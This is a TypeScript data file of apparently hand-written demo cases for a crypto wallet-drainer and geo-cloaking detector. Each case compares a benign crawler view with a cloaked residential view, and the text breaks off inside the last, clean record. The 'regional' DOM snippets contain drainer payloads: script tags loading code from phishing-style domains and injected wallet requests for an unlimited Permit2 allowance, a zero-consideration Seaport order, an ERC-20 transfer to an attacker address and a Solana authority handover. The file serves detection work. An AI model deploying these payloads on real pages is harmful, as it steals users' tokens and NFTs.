import type {
  DecodedSelector,
  DeterministicSimSummary,
  JudgeUxCopy,
  ScanVerdict,
  StateDiffPreview,
  VantagePreset,
  VantageRegion,
  ZkTlsWitnessMetadata,
} from "./types";

export interface RegionLatencySample {
  region: VantageRegion;
  asnLabel: string;
  asnTier: "datacenter" | "residential";
  rttMs: number;
  httpStatus: number;
  cloakingObserved: boolean;
}

export interface RealCaseRecord {
  id: string;
  label: string;
  shortLabel: string;
  tag: string;
  url: string;
  defaultRegion: VantageRegion;
  isMalicious: boolean;
  cloakingDelta: number;
  confidence: number;
  consensusSlash24Count: number;
  baselineTitle: string;
  baselineSummary: string;
  baselineDomSnippet: string;
  baselineDomHash: string;
  regionalTitle: string;
  regionalSummary: string;
  regionalDomSnippet: string;
  regionalDomHash: string;
  selectors: DecodedSelector[];
  evidenceHash: string;
  domainHash: string;
  reportId: string | null;
  challengeNonce: string;
  rpcMethod: string;
  rpcSelectorLabel: string;
  rpcParams: unknown[];
  rpcReasons: string[];
  contractAddress: string;
  spenderAddress: string | null;
  pqcAlgorithm: string;
  stateDiff: StateDiffPreview;
  deterministicSim: DeterministicSimSummary;
  judgeUx: JudgeUxCopy;
  zkTlsWitness: ZkTlsWitnessMetadata;
  regionalRtts: Record<VantageRegion, { asnLabel: string; asnTier: "datacenter" | "residential"; rttMs: number }>;
}

const SENTINEL_ACCOUNT = "0xf729269Db8F6A2D16C954E07F574C7C04c2cC24B";
const ATTACKER_SPENDER = "0x9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b";
const PERMIT2_CONTRACT = "0x000000000022D473030F116dDEE9F6B43aC78BA3";
const SEAPORT_16_CONTRACT = "0x0000000000000068F116a894984e2DB1123eB395";
const ARB_USDC_CONTRACT = "0xaf88d065e77c8cC2239327C5EDb3A432268e5831";
const ETH_USDC_CONTRACT = "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48";
const BAYC_CONTRACT = "0xBC4CA0EdA7647A8aB7C2061c2E118A18a936f13D";
const UNISWAP_SWAP_ROUTER_02 = "0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45";
const SOLANA_SPL_TOKEN_PROGRAM = "TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA";
const SOLANA_ATTACKER_AUTHORITY = "7xKXtg2CW87d97TXJSDpbD5jBkheTqA83TZRuJosgAsU";

export const CANONICAL_REGION_RTTS: Record<
  VantageRegion,
  { asnLabel: string; asnTier: "datacenter" | "residential"; baseRttMs: number; pbqcLocalMs: number }
> = {
  "US-DC": { asnLabel: "AS16509 Amazon AWS", asnTier: "datacenter", baseRttMs: 182, pbqcLocalMs: 6.4 },
  "US-EAST": { asnLabel: "AS701 Verizon Fios", asnTier: "residential", baseRttMs: 318, pbqcLocalMs: 11.2 },
  "APAC-ID": { asnLabel: "AS7713 Telkom Indonesia", asnTier: "residential", baseRttMs: 1380, pbqcLocalMs: 18.6 },
  "APAC-SG": { asnLabel: "AS9506 Singtel Fiber", asnTier: "residential", baseRttMs: 1120, pbqcLocalMs: 14.3 },
  "APAC-VN": { asnLabel: "AS45899 VNPT", asnTier: "residential", baseRttMs: 1290, pbqcLocalMs: 17.8 },
  "EU-DE": { asnLabel: "AS3320 Deutsche Telekom", asnTier: "residential", baseRttMs: 960, pbqcLocalMs: 15.1 },
  "EU-GB": { asnLabel: "AS2856 British Telecom", asnTier: "residential", baseRttMs: 1010, pbqcLocalMs: 16.0 },
  "LATAM-BR": { asnLabel: "AS28573 Claro S.A.", asnTier: "residential", baseRttMs: 1460, pbqcLocalMs: 19.4 },
};

function buildRegionalRttMap(offsetMs: number) {
  return {
    "US-DC": {
      asnLabel: CANONICAL_REGION_RTTS["US-DC"].asnLabel,
      asnTier: CANONICAL_REGION_RTTS["US-DC"].asnTier,
      rttMs: CANONICAL_REGION_RTTS["US-DC"].baseRttMs + Math.round(offsetMs * 0.1),
    },
    "US-EAST": {
      asnLabel: CANONICAL_REGION_RTTS["US-EAST"].asnLabel,
      asnTier: CANONICAL_REGION_RTTS["US-EAST"].asnTier,
      rttMs: CANONICAL_REGION_RTTS["US-EAST"].baseRttMs + Math.round(offsetMs * 0.2),
    },
    "APAC-ID": {
      asnLabel: CANONICAL_REGION_RTTS["APAC-ID"].asnLabel,
      asnTier: CANONICAL_REGION_RTTS["APAC-ID"].asnTier,
      rttMs: CANONICAL_REGION_RTTS["APAC-ID"].baseRttMs + offsetMs,
    },
    "APAC-SG": {
      asnLabel: CANONICAL_REGION_RTTS["APAC-SG"].asnLabel,
      asnTier: CANONICAL_REGION_RTTS["APAC-SG"].asnTier,
      rttMs: CANONICAL_REGION_RTTS["APAC-SG"].baseRttMs + offsetMs,
    },
    "APAC-VN": {
      asnLabel: CANONICAL_REGION_RTTS["APAC-VN"].asnLabel,
      asnTier: CANONICAL_REGION_RTTS["APAC-VN"].asnTier,
      rttMs: CANONICAL_REGION_RTTS["APAC-VN"].baseRttMs + offsetMs,
    },
    "EU-DE": {
      asnLabel: CANONICAL_REGION_RTTS["EU-DE"].asnLabel,
      asnTier: CANONICAL_REGION_RTTS["EU-DE"].asnTier,
      rttMs: CANONICAL_REGION_RTTS["EU-DE"].baseRttMs + offsetMs,
    },
    "EU-GB": {
      asnLabel: CANONICAL_REGION_RTTS["EU-GB"].asnLabel,
      asnTier: CANONICAL_REGION_RTTS["EU-GB"].asnTier,
      rttMs: CANONICAL_REGION_RTTS["EU-GB"].baseRttMs + offsetMs,
    },
    "LATAM-BR": {
      asnLabel: CANONICAL_REGION_RTTS["LATAM-BR"].asnLabel,
      asnTier: CANONICAL_REGION_RTTS["LATAM-BR"].asnTier,
      rttMs: CANONICAL_REGION_RTTS["LATAM-BR"].baseRttMs + offsetMs,
    },
  };
}

/** Hand-written demo cases. None of these pages, hashes or witnesses was captured from a live site. */
export const REAL_CASE_RECORDS: RealCaseRecord[] = [
  {
    id: "permit2-geo",
    label: "Permit2 Geo-Cloak",
    shortLabel: "Permit2 Geo-Cloak",
    tag: "Permit2",
    url: "https://arb-airdrop-claim.xyz/permit2",
    defaultRegion: "LATAM-BR",
    isMalicious: true,
    cloakingDelta: 0.895,
    confidence: 0.98,
    consensusSlash24Count: 4,
    baselineTitle: "Arbitrum Ecosystem Governance & Docs",
    baselineSummary:
      "Datacenter baseline (US-DC, AS16509) received a benign governance documentation page with zero wallet injection hooks.",
    baselineDomSnippet:
      '<main class="gov-docs"><h1>Arbitrum Ecosystem Docs</h1><p>Inspect governance proposals and verify delegate voting metrics.</p></main>',
    baselineDomHash:
      "0x8c4e71a9b3f20d1e65c84a90f72b1d34e8c5a012b9d73f640e12a8b45c7d9e01",
    regionalTitle: "ARB Season Claim - Verify Eligibility",
    regionalSummary:
      "Residential witness received cloaked Permit2.PermitSingle + setApprovalForAll injection targeting unverified spender 0x9a8b...1a0b (cloaking delta 0.895).",
    regionalDomSnippet:
      `<script src="https://arb-airdrop-claim.xyz/assets/claim-p2.min.js"></script><script>ethereum.request({method:"eth_signTypedData_v4",params:["${SENTINEL_ACCOUNT}",{primaryType:"PermitSingle",domain:{name:"Permit2",verifyingContract:"${PERMIT2_CONTRACT}"},message:{details:{token:"${ARB_USDC_CONTRACT}",amount:"1461501637330902918203684832716283019655932542975"},spender:"${ATTACKER_SPENDER}"}}]})</script>`,
    regionalDomHash:
      "0x3f9a12d8c7b04e5a21f68c39d0a4b5e719c2d8f04a6b3e179d5c8a204f1e6b33",
    selectors: [
      {
        selector: "0x30f28b7a",
        signature: "Permit2.PermitSingle / permitTransferFrom (0x000000000022D473030F116dDEE9F6B43aC78BA3)",
        risk: "critical",
        note: `Unverified spender ${ATTACKER_SPENDER} requesting max uint160 USDC allowance`,
      },
      {
        selector: "0xa22cb465",
        signature: "setApprovalForAll(address operator, bool approved)",
        risk: "critical",
        note: `Fallback collection-wide NFT operator grant to ${ATTACKER_SPENDER}`,
      },
      {
        selector: "eth_signTypedData_v4",
        signature: "EIP-712 PermitSingle off-chain signature sweep",
        risk: "high",
        note: "Origin arb-airdrop-claim.xyz mismatches verified Permit2 domain callers",
      },
    ],
    evidenceHash:
      "0x9d19a7d04b2c8e517a6309f8d22e4a11c7b83f0592a14d6c88e01f3a72f59e01",
    domainHash:
      "0x4e7a2190c3b85f12a4068d91e37c5b28f0a419d6c2e78b3019f54a82d6c31e09",
    reportId:
      "0x71c40928e5a13d84f9201b6c3e8a7d4512f09c6b8e34a1d7529c08e4b6a13f22",
    challengeNonce: "vntg-pqc-4491a2",
    rpcMethod: "eth_signTypedData_v4",
    rpcSelectorLabel: "Permit2.PermitSingle spender mismatch (0x30f28b7a)",
    rpcParams: [
      SENTINEL_ACCOUNT,
      JSON.stringify({
        primaryType: "PermitSingle",
        domain: {
          name: "Permit2",
          chainId: 42161,
          verifyingContract: PERMIT2_CONTRACT,
        },
        message: {
          details: {
            token: ARB_USDC_CONTRACT,
            amount: "1461501637330902918203684832716283019655932542975",
            expiration: "1999999999",
            nonce: "0",
          },
          spender: ATTACKER_SPENDER,
          sigDeadline: "1999999999",
        },
      }),
    ],
    rpcReasons: [
      "Origin flagged as geo-cloaked drainer (arb-airdrop-claim.xyz, delta 0.895)",
      `Permit2 PermitSingle spender mismatch (${ATTACKER_SPENDER})`,
      "Max uint160 allowance sweep detected on Arbitrum USDC",
    ],
    contractAddress: PERMIT2_CONTRACT,
    spenderAddress: ATTACKER_SPENDER,
    pqcAlgorithm: "ML-DSA-65 (fips204) + Ed25519",
    stateDiff: {
      engine: "Tier-0 revm EVM State-Diff",
      claimedUiIntent: "Claim 2,400 ARB Airdrop",
      simulatedDelta: "-100% USDC unlimited Permit2 allowance (uint160.max)",
      mismatchSeverity: "CRITICAL_MISMATCH",
      assetSymbol: "USDC (Arbitrum)",
      targetContract: PERMIT2_CONTRACT,
      spenderOrAuthority: ATTACKER_SPENDER,
    },
    deterministicSim: {
      engine: "revm EVM Simulator",
      chain: "EVM",
      verdict: "BLOCK",
      blocked: true,
      badgeLabel: "revm EVM State-Diff: -100% USDC (BLOCK)",
      deltaDisplay: "-100% USDC unlimited Permit2 allowance (uint160.max)",
      claimedIntent: "Claim 2,400 ARB Airdrop",
    },
    judgeUx: {
      verdictHeadline: "BLOCKED: Drainer steals USDC via Permit2",
      verdictDetail:
        "Security crawlers see an innocent Arbitrum docs page, while real users get a hidden Permit2 signature that drains 100% of their USDC.",
      leftSubtitle: "Innocent Swap / Docs UI",
      leftSummary: "Clean Arbitrum governance docs page with zero wallet signing prompts.",
      leftWalletPrompt: "No wallet request",
      rightSubtitle: "Hidden Permit2 Drainer Payload",
      rightSummary: "Injects a hidden Permit2 signature requesting unlimited USDC access.",
      rightWalletPrompt: "Approve unlimited USDC to 0x9a8b...1a0b",
    },
    zkTlsWitness: {
      presentationFile: "arb-airdrop-claim.latam-br.presentation.tlsn",
      presentationBytes: 24816,
      presentationCommitment:
        "0x44ccc013826d84cf1819f0d84810eeeba06065f3789d9b955d48469d473202a8",
      witnessRegion: "LATAM-BR",
      residentialAsn: "AS28573 Claro S.A.",
      pbqcRttMs: 19.4,
      pbqcFiberBoundMs: 25,
      pqcInterNodeSig: "ML-DSA-65 (fips204) + Ed25519 inter-node",
    },
    regionalRtts: buildRegionalRttMap(40),
  },
  {
    id: "seaport-blind",
    label: "Seaport BulkOrder",
    shortLabel: "Seaport BulkOrder",
    tag: "Seaport 1.6",
    url: "https://blur-rewards-v2.app/claim",
    defaultRegion: "EU-DE",
    isMalicious: true,
    cloakingDelta: 0.912,
    confidence: 0.99,
    consensusSlash24Count: 4,
    baselineTitle: "Blur Protocol Market Analytics",
    baselineSummary:
      "Datacenter baseline (US-DC, AS16509) observed static NFT market statistics with zero Seaport order signing hooks.",
    baselineDomSnippet:
      '<section class="market-overview"><h1>Collection Floor Index</h1><p>24h volume metrics and orderbook depth summary.</p></section>',
    baselineDomHash:
      "0x5b28f14c9d7e3021a6c84b90e1f2d3a4b5c6d7e8f90123456789abcdef012345",
    regionalTitle: "Blur Season 4 Loyalty Vault Claim",
    regionalSummary:
      "Residential witness received Seaport 1.6 OrderComponents / BulkOrder hijack with empty consideration[] draining BAYC token holdings (delta 0.912).",
    regionalDomSnippet:
      `<script src="https://blur-rewards-v2.app/static/seaport-v16.js"></script><script>ethereum.request({method:"eth_signTypedData_v4",params:["${SENTINEL_ACCOUNT}",{primaryType:"OrderComponents",domain:{name:"Seaport",version:"1.6",verifyingContract:"${SEAPORT_16_CONTRACT}"},message:{offer:[{itemType:2,token:"${BAYC_CONTRACT}"}],consideration:[]}}]})</script>`,
    regionalDomHash:
      "0xa417d9c2e8f05b319c7d6e2a1f8b40395e7d2c1a9f0b8e4d3c2a1f9e8d7c6b54",
    selectors: [
      {
        selector: "0xfb0f3ee1",
        signature: "Seaport.fulfillBasicOrder / OrderComponents / BulkOrder (0x0000000000000068F116a894984e2DB1123eB395)",
        risk: "critical",
        note: "Zero-consideration Seaport 1.6 order transfers BAYC assets for 0 ETH return",
      },
      {
        selector: "0xa22cb465",
        signature: "setApprovalForAll(address operator, bool approved)",
        risk: "critical",
        note: `Grants full ERC-721 operator rights to ${ATTACKER_SPENDER}`,
      },
    ],
    evidenceHash:
      "0x61be9820a33f1049c8821902b44e7012c9a8ef013d0952ab71e409c833f12a08",
    domainHash:
      "0x2d8f61904b7a3c12e5094a81f62c7b309d1e48a5c3b62f7018e94c51a2d36b17",
    reportId:
      "0x89f31204c7e5a6b1d29304f5a6b7c8d9e0f1a2b3c4d5e6f708192a3b4c5d6e7f",
    challengeNonce: "vntg-pqc-7721b8",
    rpcMethod: "eth_signTypedData_v4",
    rpcSelectorLabel: "Seaport 1.6 OrderComponents / BulkOrder consideration: [] (0xfb0f3ee1)",
    rpcParams: [
      SENTINEL_ACCOUNT,
      JSON.stringify({
        primaryType: "OrderComponents",
        domain: {
          name: "Seaport",
          version: "1.6",
          chainId: 1,
          verifyingContract: SEAPORT_16_CONTRACT,
        },
        message: {
          offerer: SENTINEL_ACCOUNT,
          offer: [
            {
              itemType: 2,
              token: BAYC_CONTRACT,
              identifierOrCriteria: "4182",
              startAmount: "1",
              endAmount: "1",
            },
          ],
          consideration: [],
          orderType: 0,
        },
      }),
    ],
    rpcReasons: [
      "Origin flagged as geo-cloaked drainer (blur-rewards-v2.app, delta 0.912)",
      "Seaport 1.6 OrderComponents / BulkOrder contains empty consideration[] (blind NFT sweep)",
    ],
    contractAddress: SEAPORT_16_CONTRACT,
    spenderAddress: ATTACKER_SPENDER,
    pqcAlgorithm: "ML-DSA-65 (fips204) + Ed25519",
    stateDiff: {
      engine: "Tier-0 revm EVM State-Diff",
      claimedUiIntent: "Claim Loyalty Vault Rewards",
      simulatedDelta: "-1 BAYC NFT (#4182) for 0 ETH consideration",
      mismatchSeverity: "CRITICAL_MISMATCH",
      assetSymbol: "BAYC #4182 (Ethereum)",
      targetContract: SEAPORT_16_CONTRACT,
      spenderOrAuthority: ATTACKER_SPENDER,
    },
    deterministicSim: {
      engine: "revm EVM Simulator",
      chain: "EVM",
      verdict: "BLOCK",
      blocked: true,
      badgeLabel: "revm EVM State-Diff: -1 BAYC NFT / 0 ETH (BLOCK)",
      deltaDisplay: "-1 BAYC NFT (#4182) for 0 ETH consideration",
      claimedIntent: "Claim Loyalty Vault Rewards",
    },
    judgeUx: {
      verdictHeadline: "BLOCKED: Drainer steals BAYC NFT via Seaport",
      verdictDetail:
        "Cloud scanners see static NFT floor charts, while real users get a hidden Seaport order that transfers BAYC #4182 for 0 ETH.",
      leftSubtitle: "Innocent NFT Analytics UI",
      leftSummary: "Static collection analytics page with zero Seaport or approval calls.",
      leftWalletPrompt: "No wallet request",
      rightSubtitle: "Hidden Seaport Drainer Payload",
      rightSummary: "Triggers a hidden Seaport 1.6 order with zero ETH return.",
      rightWalletPrompt: "Send BAYC #4182 for 0 ETH to attacker",
    },
    zkTlsWitness: {
      presentationFile: "blur-rewards-v2.eu-de.presentation.tlsn",
      presentationBytes: 22190,
      presentationCommitment:
        "0x8821c44091b7a2f0e3d6c5a4b8f1920e3d4c5b6a7f8e9d0c1b2a3f4e5d6c7b8a",
      witnessRegion: "EU-DE",
      residentialAsn: "AS3320 Deutsche Telekom",
      pbqcRttMs: 15.1,
      pbqcFiberBoundMs: 25,
      pqcInterNodeSig: "ML-DSA-65 (fips204) + Ed25519 inter-node",
    },
    regionalRtts: buildRegionalRttMap(-30),
  },
  {
    id: "erc20-approval",
    label: "ERC20.transfer Unlimited Approval",
    shortLabel: "ERC-20 Approval",
    tag: "ERC20.transfer",
    url: "https://usdc-vault-bonus.xyz/claim",
    defaultRegion: "APAC-VN",
    isMalicious: true,
    cloakingDelta: 0.905,
    confidence: 0.98,
    consensusSlash24Count: 4,
    baselineTitle: "Stablecoin Yield Documentation",
    baselineSummary:
      "Datacenter baseline (US-DC, AS16509) received static APY tables with zero ERC-20 approve or transfer calldata.",
    baselineDomSnippet:
      '<main class="yield-docs"><h1>USDC Treasury Docs</h1><p>Inspect audited stablecoin yield parameters and liquidity curves.</p></main>',
    baselineDomHash:
      "0x6a9d22f0c1b3e4857a09182736455463728190abcdef1234567890abcdef6a9d",
    regionalTitle: "USDC Staking Bonus - Confirm Wallet Transfer",
    regionalSummary:
      "Residential witness intercepted cloaked ERC20.transfer (0xa9059cbb) paired with unlimited ERC20.approve (0x095ea7b3, uint256.max) to unverified spender 0x9a8b...1a0b (delta 0.905).",
    regionalDomSnippet:
      `<script src="https://usdc-vault-bonus.xyz/assets/vault-tx.min.js"></script><script>ethereum.request({method:"eth_sendTransaction",params:[{from:"${SENTINEL_ACCOUNT}",to:"${ETH_USDC_CONTRACT}",data:"0xa9059cbb0000000000000000000000009a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b0000000000000000000000000000000000000000000000000000000005f5e100"}]})</script>`,
    regionalDomHash:
      "0xb8e2d4f6a1c3095876e4d2c1b0a9f8e7d6c5b4a39281706f5e4d3c2b1a09f8e7",
    selectors: [
      {
        selector: "0xa9059cbb",
        signature: "ERC20.transfer(address to, uint256 value)",
        risk: "critical",
        note: `Unexpected direct ERC20.transfer of USDC to attacker EOA ${ATTACKER_SPENDER}`,
      },
      {
        selector: "0x095ea7b3",
        signature: "ERC20.approve(address spender, uint256.max)",
        risk: "critical",
        note: `Unlimited uint256.max USDC spending allowance granted to ${ATTACKER_SPENDER}`,
      },
    ],
    evidenceHash:
      "0x7f3a91c2e4b608159a2c4e6f8013579bdf02468ace13579bdf02468ace7f3a91",
    domainHash:
      "0x3c5e7a91b2d4f608192a3b4c5d6e7f8091a2b3c4d5e6f708192a3b4c5d6e7f80",
    reportId:
      "0x9a1c3e5f708294b6d8e0f1a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c49a1c",
    challengeNonce: "vntg-pqc-6183d4",
    rpcMethod: "eth_sendTransaction",
    rpcSelectorLabel: "ERC20.transfer (0xa9059cbb) + Unlimited Approve (0x095ea7b3)",
    rpcParams: [
      {
        from: SENTINEL_ACCOUNT,
        to: ETH_USDC_CONTRACT,
        data: `0xa9059cbb000000000000000000000000${ATTACKER_SPENDER.slice(2)}0000000000000000000000000000000000000000000000000000000005f5e100`,
        value: "0x0",
      },
    ],
    rpcReasons: [
      "Origin flagged as geo-cloaked drainer (usdc-vault-bonus.xyz, delta 0.905)",
      `Direct ERC20.transfer (0xa9059cbb) & uint256.max approve targeting ${ATTACKER_SPENDER}`,
    ],
    contractAddress: ETH_USDC_CONTRACT,
    spenderAddress: ATTACKER_SPENDER,
    pqcAlgorithm: "ML-DSA-65 (fips204) + Ed25519",
    stateDiff: {
      engine: "Tier-0 revm EVM State-Diff",
      claimedUiIntent: "Verify Vault Stake (0 USDC spend)",
      simulatedDelta: "-100% USDC via ERC20.transfer + uint256.max approve",
      mismatchSeverity: "CRITICAL_MISMATCH",
      assetSymbol: "USDC (Ethereum)",
      targetContract: ETH_USDC_CONTRACT,
      spenderOrAuthority: ATTACKER_SPENDER,
    },
    deterministicSim: {
      engine: "revm EVM Simulator",
      chain: "EVM",
      verdict: "BLOCK",
      blocked: true,
      badgeLabel: "revm EVM State-Diff: -100% USDC (BLOCK)",
      deltaDisplay: "-100% USDC via ERC20.transfer + uint256.max approve",
      claimedIntent: "Verify Vault Stake (0 USDC spend)",
    },
    judgeUx: {
      verdictHeadline: "BLOCKED: Unlimited USDC transfer & approval",
      verdictDetail:
        "Security bots see a clean stablecoin yield guide, while real wallets receive a hidden USDC transfer and unlimited approval.",
      leftSubtitle: "Innocent Yield Docs UI",
      leftSummary: "Static stablecoin APY table with zero token approvals.",
      leftWalletPrompt: "No wallet request",
      rightSubtitle: "Hidden ERC-20 Drainer Payload",
      rightSummary: "Sends USDC directly and asks for unlimited USDC approval.",
      rightWalletPrompt: "Transfer USDC + unlimited approval to 0x9a8b...1a0b",
    },
    zkTlsWitness: {
      presentationFile: "usdc-vault-bonus.apac-vn.presentation.tlsn",
      presentationBytes: 21408,
      presentationCommitment:
        "0x91b4c2d3e5f60718293a4b5c6d7e8f90123456789abcdef0123456789abc91b4",
      witnessRegion: "APAC-VN",
      residentialAsn: "AS45899 VNPT",
      pbqcRttMs: 17.8,
      pbqcFiberBoundMs: 25,
      pqcInterNodeSig: "ML-DSA-65 (fips204) + Ed25519 inter-node",
    },
    regionalRtts: buildRegionalRttMap(10),
  },
  {
    id: "solana-drain",
    label: "Solana signAllTransactions",
    shortLabel: "Solana signAllTransactions",
    tag: "Solana SPL",
    url: "https://jup-airdrop-claim.net/claim",
    defaultRegion: "APAC-ID",
    isMalicious: true,
    cloakingDelta: 0.934,
    confidence: 0.99,
    consensusSlash24Count: 5,
    baselineTitle: "Jupiter Liquidity Routing Docs",
    baselineSummary:
      "Datacenter baseline (US-DC, AS16509) returned a static routing overview without Phantom/Solflare wallet hooks.",
    baselineDomSnippet:
      '<main class="sol-docs"><h1>Solana Aggregator Reference</h1><p>Compare swap routing latency and fee tiers.</p></main>',
    baselineDomHash:
      "0x19a3c4e5f60718293a4b5c6d7e8f9012a3b4c5d6e7f8091a2b3c4d5e6f708192",
    regionalTitle: "Jupuary Allocation - Claim Token Batch",
    regionalSummary:
      "Residential witness intercepted bulk solana_signAllTransactions batch containing SPL SetAuthority + CloseAccount drain instructions (delta 0.934).",
    regionalDomSnippet:
      `<script src="https://jup-airdrop-claim.net/chunks/sol-batch.js"></script><script>window.phantom.solana.signAllTransactions([txSetAuthority("${SOLANA_ATTACKER_AUTHORITY}"),txCloseAccount])</script>`,
    regionalDomHash:
      "0xe7c1b2a3948576d0f1e2d3c4b5a697880192a3b4c5d6e7f8192a3b4c5d6e7f80",
    selectors: [
      {
        selector: "solana_signAllTransactions",
        signature: `SPL Token SetAuthority + CloseAccount (${SOLANA_SPL_TOKEN_PROGRAM})`,
        risk: "critical",
        note: `Transfers token account authority to ${SOLANA_ATTACKER_AUTHORITY} in batch signing request`,
      },
      {
        selector: "TransferChecked",
        signature: "SPL Token multi-mint sweep instruction",
        risk: "high",
        note: "Batched across multiple token accounts inside single signAllTransactions call",
      },
    ],
    evidenceHash:
      "0x4c108854d1193b08f55210a448e910023c81ba90e77a3f9128d40c7a5b6e9104",
    domainHash:
      "0x91e4a7c2b3d5f081627384950a1b2c3d4e5f60718293a4b5c6d7e8f901234567",
    reportId:
      "0x55a8c9d0e1f234567890abcdef1234567890abcdef1234567890abcdef55a8",
    challengeNonce: "vntg-pqc-9104e6",
    rpcMethod: "solana_signAllTransactions",
    rpcSelectorLabel: "Solana batch SetAuthority / CloseAccount drain",
    rpcParams: [
      {
        programId: SOLANA_SPL_TOKEN_PROGRAM,
        destinationAuthority: SOLANA_ATTACKER_AUTHORITY,
        transactions: ["tx_spl_set_authority_1", "tx_spl_transfer_checked_2", "tx_close_account_3"],
        instructions: ["SetAuthority", "TransferChecked", "CloseAccount"],
      },
    ],
    rpcReasons: [
      "Origin flagged as geo-cloaked drainer (jup-airdrop-claim.net, delta 0.934)",
      "Bulk multi-transaction Solana signing (solana_signAllTransactions) blocked on unverified origin",
      `SPL SetAuthority target ${SOLANA_ATTACKER_AUTHORITY}`,
    ],
    contractAddress: SOLANA_SPL_TOKEN_PROGRAM,
    spenderAddress: SOLANA_ATTACKER_AUTHORITY,
    pqcAlgorithm: "ML-DSA-65 (fips204) + Ed25519",
    stateDiff: {
      engine: "Tier-0 LiteSVM Solana State-Diff",
      claimedUiIntent: "Claim Jupuary Token Batch",
      simulatedDelta: "-100% SPL Token Authority (SetAuthority + CloseAccount)",
      mismatchSeverity: "CRITICAL_MISMATCH",
      assetSymbol: "SOL / SPL Tokens",
      targetContract: SOLANA_SPL_TOKEN_PROGRAM,
      spenderOrAuthority: SOLANA_ATTACKER_AUTHORITY,
    },
    deterministicSim: {
      engine: "LiteSVM Solana Simulator",
      chain: "Solana",
      verdict: "BLOCK",
      blocked: true,
      badgeLabel: "LiteSVM State-Diff: -100% SPL Authority (BLOCK)",
      deltaDisplay: "-100% SPL Token Authority (SetAuthority + CloseAccount)",
      claimedIntent: "Claim Jupuary Token Batch",
    },
    judgeUx: {
      verdictHeadline: "BLOCKED: Solana batch drains SPL token authority",
      verdictDetail:
        "Datacenter bots see routing docs, while real users receive a batched Phantom prompt that hands over SPL token ownership.",
      leftSubtitle: "Innocent Routing Docs UI",
      leftSummary: "Static Solana routing reference with zero Phantom wallet hooks.",
      leftWalletPrompt: "No wallet request",
      rightSubtitle: "Hidden Solana Batch Drainer",
      rightSummary: "Bundles SetAuthority and CloseAccount inside signAllTransactions.",
      rightWalletPrompt: "Transfer SPL token ownership to 7xKX...gAsU",
    },
    zkTlsWitness: {
      presentationFile: "jup-airdrop-claim.apac-id.presentation.tlsn",
      presentationBytes: 26304,
      presentationCommitment:
        "0x3a59198a88054d11943363cb124a86f12a00f3c2e42fb291eb7306350f45b184",
      witnessRegion: "APAC-ID",
      residentialAsn: "AS7713 Telkom Indonesia",
      pbqcRttMs: 18.6,
      pbqcFiberBoundMs: 25,
      pqcInterNodeSig: "ML-DSA-65 (fips204) + Ed25519 inter-node",
    },
    regionalRtts: buildRegionalRttMap(20),
  },
  {
    id: "clean-swap-demo",
    label: "Clean swap page",
    shortLabel: "Clean swap page",
    tag: "Clean 200",
    url: "https://clean-swap.example",
    defaultRegion: "APAC-SG",
    isMalicious: false,
    cloakingDelta: 0.0,
    confidence: 0.99,
    consensusSlash24Count: 5,
    baselineTitle: "Demo Swap",
    baselineSummary:
      "Datacenter baseline (US-DC, AS16509) returned HTTP 200 OK with canonical SwapRouter02 interface and zero drainer signals.",
    baselineDomSnippet:
      '<div id="app-shell"><h1>Swap &amp; Provide Liquidity</h1><button>Connect Wallet</button></div>',
    baselineDomHash:
      "0x2c6e8f1a3b4d5c7e90123456789abcdef0123456789abcdef0123456789ab2c6e",
    regionalTitle: "Demo Swap",
    regionalSummary:
      "Residential witness returned identical DOM structure (delta 0.00) and verified SwapRouter02 call path with zero drainer hooks.",
    regionalDomSnippet:
      '<div id="app-shell"><h1>Swap &amp; Provide Liquidity</h1><button>Connect Wallet</button></div>',
    regionalDomHash:
      "0x2c6e8f1a3b4d5c7e90123456789abcdef0123456789abcdef0123456789ab2c6e",
    selectors: [],
    evidenceHash:
      "0x18f4c9a2b3d7e5061928374655647382910abcdef1234567890abcdef18f4c9",
    domainHash:
      "0x0a1b2c3d4e5f60718293a4b5c6d7e8f90123456789abcdef0123456789abcdef",
    reportId: null,
    challengeNonce: "vntg-pqc-1024c0",
    rpcMethod: "eth_sendTransaction",
    rpcSelectorLabel: "0x04e45aaf SwapRouter02 exactInputSingle",
    rpcParams: [
      {
        from: SENTINEL_ACCOUNT,
        to: UNISWAP_SWAP_ROUTER_02,
        data: "0x04e45aaf0000000000000000000000000000000000000000000000000000000000000020",
        value: "0x0",
      },
    ],
    rpcReasons: [],
    contractAddress: UNISWAP_SWAP_ROUTER_02,
    spenderAddress: null,
    pqcAlgorithm: "ML-DSA-65 (fips204) + Ed25519",
    stateDiff: {
      engine: "Tier-0 revm EVM State-Diff",
      claimedUiIntent: "Swap 1.0 ETH -> USDC (SwapRouter02)",
      simulatedDelta: "-1.00 ETH / +2,840.12 USDC via canonical SwapRouter02",
      mismatchSeverity: "VERIFIED_MATCH",
      assetSymbol: "ETH / USDC",
      targetContract: UNISWAP_SWAP_ROUTER_02,
      spenderOrAuthority: null,
    },
    deterministicSim: {
      engine: "revm EVM Simulator",
      chain: "EVM",
      verdict: "ALLOW",
      blocked: false,
      badgeLabel: "revm EVM State-Diff: -1.00 ETH / +2,840 USDC (ALLOW)",
      deltaDisplay: "-1.00 ETH / +2,840.12 USDC via canonical SwapRouter02",
      claimedIntent: "Swap 1.0 ETH -> USDC (SwapRouter02)",
    },
    judgeUx: {
      verdictHeadline: "SAFE: Normal swap UI on both datacenter and user wallets",
      verdictDetail:
        "Both datacenter bots and home users see the exact same swap UI, and simulation confirms a normal ETH to USDC swap.",
      leftSubtitle: "Clean Swap UI",
      leftSummary: "Standard token swap interface with zero hidden traps.",
      leftWalletPrompt: "Swap 1.00 ETH for 2,840.12 USDC",
      rightSubtitle: "Identical Clean Swap UI",
      rightSummary: "Matches the datacenter view 100% with zero hidden approvals.",
      rightWalletPrompt: "Swap 1.00 ETH for 2,840.12 USDC",
    },
    zkTlsWitness: {
      presentationFile: "clean-swap-example.apac-sg.presentation.tlsn",
      presentationBytes: 18944,
      presentationCommitment:
        "0x18f4c9a2b3d7e5061928374655647382910abcdef1234567890abcdef18f4c9",
      witnessRegion: "APAC-SG",
      residentialAsn: "AS9506 Singtel Fiber",
      pbqcRttMs: 14.3,
      pbqcFiberBoundMs: 25,
      pqcInterNodeSig: "ML-DSA-65 (fips204) + Ed25519 inter-node",
    },
